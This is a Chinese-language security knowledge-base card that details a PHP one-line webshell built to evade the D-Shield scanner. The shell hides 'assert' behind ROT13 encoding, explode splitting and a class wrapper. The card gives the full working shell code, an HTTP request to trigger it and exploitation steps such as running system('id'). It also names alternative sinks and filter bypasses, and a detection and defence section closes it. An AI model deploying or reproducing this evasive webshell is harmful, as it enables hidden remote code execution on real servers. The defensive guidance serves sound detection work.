---
id: web-php-rce-webshell-strrot13-explode-class-assert-evasion
title: PHP WebShell 免杀：str_rot13 运行时还原 assert + explode 分隔拆分 + 函数/类双层封装过 D盾
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-strrot13-explode-class-assert-evasion
tags:
- php
- webshell
- av-bypass
- obfuscation
- str-rot13
- explode
- class-wrapper
- d-shield
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V940
  verified_at: '2026-11-18T00:57:56+08:00'
  notes: 已对照原文全文及12张图核对：PoC（class One + str_rot13('n!ff!re!nffreg') + explode('!')[3]）与原文代码一致；图4/5/7/8为D盾空结果（零检出），图5 phpinfo显示PHP 5.5.38与卡内表述一致；函数封装仍被查、类封装零检出的层次与原文相符；dedup top候选均为不同利用链（类array_map、参数padding、迭代器拆分等）。未实际执行样本。
url: /docs/web/php/rce/web-php-rce-webshell-strrot13-explode-class-assert-evasion/
draft: false
kb_aliases:
- str_rot13 隐藏 assert
- rot13 一句话木马免杀
- explode 拆分断言函数名
- 类封装免杀一句话
- D盾 零检出 webshell
- 双层封装免杀马
---

## 一句话结论

一句话木马直接写 `assert($_REQUEST['x'])` 会被 D盾 按关键字/固定结构查出；把函数名存成 ROT13 密文 `nffreg` 让源码里不出现 `assert`，再用 `explode('!', ...)` 把 ROT13 串切成碎片、用函数与类两层封装改变调用形态后，运行时才还原出 `assert` 并执行请求参数，D盾 扫描零检出，访问时传 `x=phpinfo();` 可正常执行（原文实测 PHP 5.5.38）。

## 原理

- **字符串断言即代码执行**：PHP 5（以及开启 `zend.assertions=1` 的 PHP 7）中 `assert('代码')` 会把字符串当 PHP 代码求值，与 `eval` 等价，因此 `assert` 常被一句话木马用作 sink；PHP 8 移除了字符串断言求值。
- **检测模型是明文关键字/固定结构匹配**：D盾 这类静态查杀器对 `assert`、`eval`、`system` 等敏感函数名以及 `assert($_REQUEST[...])` 这类「敏感函数直连超全局变量」的结构建特征库；直接写出来必然命中。
- **str_rot13 把关键字推迟到运行时**：`str_rot13('nffreg')` 的返回值才是 `assert`，源码文本里只有非敏感密文 `nffreg`，字符串特征匹配失效。
- **只做一层变量函数调用仍会被查**：`$c=str_rot13('nffreg'); $c($_REQUEST['x']);` 和再套一层普通函数 `function f($a){ $b=str_rot13('nffreg'); $b($a); }` 的写法，原文实测仍被 D盾 识别——说明规则不只看函数名，还会看「解码函数 + 变量函数调用」的组合与其所在的作用域。
- **explode 拆分 + 类封装使规则失配**：先把密文写成带分隔符的长串 `n!ff!re!nffreg`，整体 ROT13 后为 `a!ss!er!assert`，再 `explode('!', ...)[3]` 取出 `assert`；密文里不再有连续 `nffreg` 片段，字符串规则与「解码后直接调用」的推断都被打断；把整个调用放进类的方法里、由实例方法触发，调用点从顶层/普通函数的「解码→变量函数」直连形态变成类内部一次普通变量调用，原文实测 D盾 零检出（同一文件用 `x=phpinfo();` 验证可执行，环境 PHP 5.5.38）。
- **为什么仍能执行**：所有拆分、解码都在运行时完成，PHP 对变量函数调用不做静态约束；`explode(...)[3]` 得到的字符串 `assert` 与直接书写完全等价。效果边界是只对抗静态正则/关键字扫描：运行时 `assert` 调用、请求参数与响应行为仍然可见。

## 触发条件

- 目标为 PHP 5.x（原文注明字符串 `assert` 适用于 PHP 5；PHP 7 需 `zend.assertions=1`，PHP 8 已移除字符串断言求值），且 `assert` 未被 `disable_functions` 禁用。
- webshell 文件已落地并可被 Web 访问（上传、写入、文件包含等前置独立）。
- 查杀对象是 D盾 一类以关键字/固定结构为主的静态扫描器，未对 `str_rot13`/`explode` 做常量折叠与数据流还原。
- 攻击者能控制请求参数（原文用 `$_REQUEST['x']`）。

## 利用步骤

1. 写最朴素形态 `<?php assert($_REQUEST['x']); ?>`，用 `x=phpinfo();` 确认 assert 字符串执行可用，同时观察 D盾 报警等级作为基线。
2. 换成 ROT13 变量函数调用，确认语法与执行：`$c=str_rot13('nffreg'); $c($_REQUEST['x']);`；此形态在原文中仍被 D盾 查出。
3. 外套普通函数：`function Sn0w($a){ $b=str_rot13('nffreg'); $b($a); } Sn0w($_REQUEST['x']);`；原文称仍绕不过 D盾。
4. 改用「分隔符 ROT13 串 + explode 取段 + 类方法」的最终形态（见 PoC），保存为可访问的 `.php` 文件。
5. 用 `x=phpinfo();` 验证执行并复扫 D盾，确认零检出；随后用 `x=system('id');`（PHP 5 下 assert 可执行任意代码）或文件读写代码完成后续操作。

## PoC

最终过 D盾 的双层封装形态（原文代码，参数名 `x`）：

```php
<?php
class One {
    function Sn0w($x){
        $c = str_rot13('n!ff!re!nffreg');   // 运行时为 a!ss!er!assert
        $str = explode('!', $c)[3];         // 取出 assert
        $str($x);
    }
}
$test = new One();
$test->Sn0w($_REQUEST['x']);
?>
```

```http
POST /shell.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

x=phpinfo();
```

逐步演进形态（均出自原文，供对照 D盾 检出差异）：

```php
<?php $c = str_rot13('nffreg'); $c($_REQUEST['x']); ?>
<?php function Sn0w($a){ $b = str_rot13('nffreg'); $b($a); } Sn0w($_REQUEST['x']); ?>
```

## 变体与关联

- **换编码/拆分函数**：ROT13 可换成 base64、异或、按位取反、`substr_replace`/`strtr` 拼接等还原手段；`explode` 的分隔符可换成任意字符，目标都是让敏感词不以完整连续字符串出现在源码里。相关：[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（函数名分片重建的系统化版本）、[[web-php-rce-webshell-xor-encoded-function-name]]、[[web-php-rce-webshell-string-not-dynamic-call-av-bypass]]。
- **超全局名被过滤时换 `$_REQUEST`**：原文 CTF 实践里目标过滤了 `_POST`、`_GET` 关键字，改用 `$_REQUEST` 取参即可继续利用；反引号命令执行 `<?php echo \`命令\`;?>` 在 `system` 被过滤时同样可用。
- **sink 不可用时的替代**：`assert` 在 PHP 8 失效或 `zend.assertions` 关闭时，类里改为回调 `system`/`passthru`（如 `array_map($this->a, $this->b)`，见 [[web-php-rce-class-array-map-assert-webshell]]）或 `create_function`（PHP < 8）。
- **边界**：仅对抗静态关键字/正则类扫描；对 RASP、内存马查杀、流量检测无效。原文未标注 D盾 版本，检出结论只对应其测试时的规则集。

## 检测与防御

- **检测**：静态扫描不能只匹配明文函数名，应对 `str_rot13`/`base64_decode`/异或/取反等解码调用的结果做常量折叠与数据流还原，识别「解码结果被当函数调用」；对 `explode` 取段后紧接函数调用的形态提高告警；类方法内出现「字符串变换→变量函数调用→超全局参数」链路也应命中。
- **运行时**：RASP/EDR hook `assert` 及动态调用，监控 PHP 进程派生子进程与异常断言调用；Web 目录文件完整性监控（新增/修改 `.php` 文件告警）。
- **防御**：生产环境 `zend.assertions=-1` 并禁用 `assert`，升级 PHP 8+；上传目录禁止 PHP 解析、Web 根目录只读；`disable_functions` 结合 RASP 使用，不能只依赖关键字黑名单。
